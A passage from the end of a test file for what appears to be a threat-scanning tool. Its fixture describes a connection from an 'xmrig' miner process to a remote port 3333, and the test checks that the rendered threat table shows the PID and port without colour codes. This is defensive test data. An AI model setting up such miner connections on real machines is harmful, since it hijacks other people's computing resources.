          connections: [{ pid: 444, remoteIp: '1.1.1.1', remotePort: 3333, process: 'xmrig' }],
          crontabs: [],
        },
        findings: [],
        nextSteps: [],
      },
      { noColor: true },
    );
    expect(threatTableOut).toContain('444');
    expect(threatTableOut).toContain('3333');
    expect(threatTableOut).not.toContain('\x1b[');
  });
});
